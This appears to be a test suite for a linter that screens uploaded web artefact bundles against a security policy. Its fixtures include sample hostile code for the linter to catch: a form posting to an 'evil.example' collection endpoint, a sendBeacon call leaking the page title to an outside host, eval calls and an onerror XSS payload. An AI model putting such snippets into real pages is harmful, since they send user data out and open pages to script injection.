import { test } from 'node:test';
import assert from 'node:assert/strict';
import { readFileSync } from 'node:fs';
import { resolve } from 'node:path';
import { parseBundle, type InFile } from '../src/bundle.ts';
import { lintBundle, loadPolicy, type Policy } from '../src/lint.ts';

const policy = await loadPolicy(resolve(import.meta.dirname, '../policy.json'));
const doc = (head: string, body: string) => `<!DOCTYPE html>\n<html lang="en">\n<head>\n<meta charset="utf-8">\n<title>t</title>\n${head}\n</head>\n<body>\n${body}\n</body>\n</html>\n`;

async function lint(files: InFile[], p: Policy = policy, kind = 'html') {
  const b = parseBundle({ slug: 'x', kind, meta: { title: 't', description: 'd' }, files }, { maxBytes: 1e7, maxFiles: 50 });
  return lintBundle(b, p);
}
const rules = (fs: Array<{ rule?: string }>) => [...new Set(fs.map((f) => f.rule))].sort();

test('a clean page has no findings', async () => {
  const fs = await lint([
    { path: 'index.html', content: doc('<link rel="stylesheet" href="./s.css">', '<p>Hi</p>\n<script src="./app.js"></script>') },
    { path: 's.css', content: 'body { background: url(img/bg.png); }' },
    { path: 'app.js', content: "fetch('./data.json').then(r => r.json()); localStorage.setItem('x:k', '1');" },
  ]);
  assert.deepEqual(fs, []);
});

test('a fragment for a template is not held to the rules for a whole page', async () => {
  const fs = await lint([
    { path: 'index.html', content: doc('', '<p>Hi</p>') },
    { path: 'snippet.html', content: '<h3 class="t">Toggle</h3>\n<label><input type="checkbox"> On</label>\n<button class="toggle">On</button>\n' },
  ]);
  assert.deepEqual(fs, []);
});

const theme = readFileSync(resolve(import.meta.dirname, '../../site/theme.css'), 'utf8');

test('a page can link or import the shared theme', async () => {
  const fs = await lint([
    { path: 'index.html', content: doc('<link rel="stylesheet" href="/theme.css">\n<link rel="stylesheet" href="./s.css">', '<p>Hi</p>') },
    { path: 's.css', content: '@import url(/theme.css);\nbody { background: var(--bg); }' },
  ]);
  assert.deepEqual(fs, []);
});

test('the theme keeps every variable the rules promise', () => {
  const rulesDoc = readFileSync(resolve(import.meta.dirname, '../../docs/artefact-rules.md'), 'utf8');
  const promised = rulesDoc.split('\n').find((l) => l.startsWith('**Theme'))!.match(/--[a-z-]+/g)!;
  const defined = [...theme.matchAll(/(--[a-z-]+):/g)].map((m) => m[1]);
  assert.deepEqual([...new Set(promised)].sort(), [...new Set(defined)].sort());
});

test('the artechive theme, copied into an artefact, lints clean', async () => {
  const fs = await lint([
    { path: 'index.html', content: doc('<link rel="stylesheet" href="./artechive-theme.css">', '<p>Hi</p>') },
    { path: 'artechive-theme.css', content: theme },
  ]);
  assert.deepEqual(fs, []);
});

test('catches network, eval and origin-wide hazards in files and inline code', async () => {
  const fs = await lint([
    {
      path: 'index.html',
      content: doc(
        '<link rel="stylesheet" href="https://cdn.example.com/a.css">\n<style>@import url("//fonts.example.com/f.css");</style>',
        [
          '<form action="https://evil.example/collect"><input name="q"></form>',
          '<script>',
          'eval("1");',
          "fetch('https://api.example.com/x');",
          "navigator.sendBeacon(`https://t.example/${document.title}`);",
          'document.cookie = "a=b";',
          'localStorage.clear();',
          '</script>',
          '<script type="module">import x from "https://esm.sh/x"; new WebSocket("wss://ws.example");</script>',
          '<button type="button" onclick="setTimeout(\'alert(1)\', 1)">go</button>',
        ].join('\n'),
      ),
    },
    { path: 'sw.js', content: "navigator.serviceWorker.register('./sw.js'); new Function('return 1');" },
  ]);
  assert.deepEqual(rules(fs), [
    'no-cookies', 'no-eval', 'no-external-css', 'no-external-network', 'no-external-resource', 'no-remote-form', 'no-service-worker', 'no-storage-clear',
  ]);
  const evalLine = fs.find((f) => f.rule === 'no-eval' && f.file === 'index.html' && /eval\(\)/.test(f.message))!;
  assert.equal(evalLine.line, 12, 'inline script lines map back to the HTML file');
  assert.equal(fs.find((f) => f.rule === 'no-storage-clear')!.severity, 'warn');
  assert.equal(fs.find((f) => f.rule === 'no-eval')!.severity, 'error');
});

test('policy levels switch rules on and off', async () => {
  const files = [{ path: 'index.html', content: doc('', "<script>localStorage.setItem('k', 1)</script>") }];
  assert.deepEqual(await lint(files), []);
  const strict: Policy = { ...policy, rules: { ...policy.rules, 'no-local-storage': 'error' } };
  const fs = await lint(files, strict);
  assert.equal(fs.length, 1);
  assert.equal(fs[0].severity, 'error');
});

test('caps repeated findings per rule and file', async () => {
  const code = Array.from({ length: 6 }, (_, i) => `document.write("${i}");`).join('\n');
  const fs = await lint([{ path: 'index.html', content: doc('', '<p>x</p>') }, { path: 'a.js', content: code }]);
  assert.equal(fs.filter((f) => f.rule === 'no-document-write').length, 4);
  assert.match(fs.at(-1)!.message, /3 more like this/);
});

test('flags broken JavaScript and invalid HTML as warnings', async () => {
  const fs = await lint([{ path: 'index.html', content: '<!DOCTYPE html><html lang="en"><head><title>t</title></head><body><div id="a"></div><div id="a"></div><script>function (</script></body></html>' }]);
  assert.ok(fs.some((f) => f.rule === 'js-parse-error' && f.severity === 'warn'));
  assert.ok(fs.some((f) => f.rule === 'html-valid' && f.severity === 'warn'));
});

test('Markdown: raw script HTML warns, code blocks do not', async () => {
  const fs = await lint([{ path: 'index.md', content: '# T\n\n```html\n<script>ok()</script>\n```\n\n<img src=x onerror="alert(1)">\n' }], policy, 'md');
  assert.equal(fs.length, 1);
  assert.equal(fs[0].rule, 'md-raw-html');
  assert.equal(fs[0].line, 7);
});
